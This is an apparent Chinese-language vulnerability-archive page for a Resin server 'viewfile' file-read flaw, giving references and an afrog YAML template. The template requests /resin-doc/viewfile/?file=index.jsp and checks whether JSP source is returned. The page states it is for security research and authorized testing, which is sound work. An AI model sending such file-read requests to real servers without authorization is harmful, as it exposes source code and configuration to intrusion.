---
title: 'resin-viewfile-fileread: resin viewfile fileread'
cve: ''
severity: 高危
type: ''
vendor: ''
product: resin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/resin-viewfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/_fkUgoC_DldONtkzuK12vYbFfO5F5UA-nbmdSULwbQ2SVTwXuJSsdcL6xftFptrwG3mT5VWFlA
references:
- https://lcx.cc/post/4167/
- https://zhuanlan.zhihu.com/p/692519669
- https://www.exploit-db.com/exploits/26073
- https://cn-sec.com/archives/72453.html
- https://cve.imfht.com/poc_detail/2efd4819a08606196ef5028a8c0daa9b53693545
- https://blkstone.github.io/2017/10/30/resin-attack-vectors/
- https://www.zixuephp.com/html/hkgf/2015_04/27625.html
- https://github.com/gakki429/Resin_Attack/blob/master/config/rules.txt
- https://www.kb.cert.org/vuls/id/305208
- https://www.exploit-db.com/exploits/30038
---

# resin-viewfile-fileread: resin viewfile fileread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_fkUgoC_DldONtkzuK12vYbFfO5F5UA-nbmdSULwbQ2SVTwXuJSsdcL6xftFptrwG3mT5VWFlA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：resin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

resin viewfile fileread

## PoC

```yaml
id: resin-viewfile-fileread

info:
  name: resin viewfile fileread
  author: whynot
  severity: high
  verified: true
  description: |-
    resin viewfile fileread
  tags: resin,fileread
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /resin-doc/viewfile/?file=index.jsp
    expression: response.status == 200 && response.body.bcontains(bytes("%@ page session=\"false\" import=\"com.caucho.vfs.*, com.caucho.server.webapp.*\" %"))
expression: r0()
```

独立文件：[`pocs/2025/2025_resin-viewfile-fileread-resin-viewfile-fileread.yaml`](../../pocs/2025/2025_resin-viewfile-fileread-resin-viewfile-fileread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/resin-viewfile-fileread.yaml
- https://lcx.cc/post/4167/
- https://zhuanlan.zhihu.com/p/692519669
- https://www.exploit-db.com/exploits/26073
- https://cn-sec.com/archives/72453.html
- https://cve.imfht.com/poc_detail/2efd4819a08606196ef5028a8c0daa9b53693545
- https://blkstone.github.io/2017/10/30/resin-attack-vectors/
- https://www.zixuephp.com/html/hkgf/2015_04/27625.html
- https://github.com/gakki429/Resin_Attack/blob/master/config/rules.txt
- https://www.kb.cert.org/vuls/id/305208
- https://www.exploit-db.com/exploits/30038
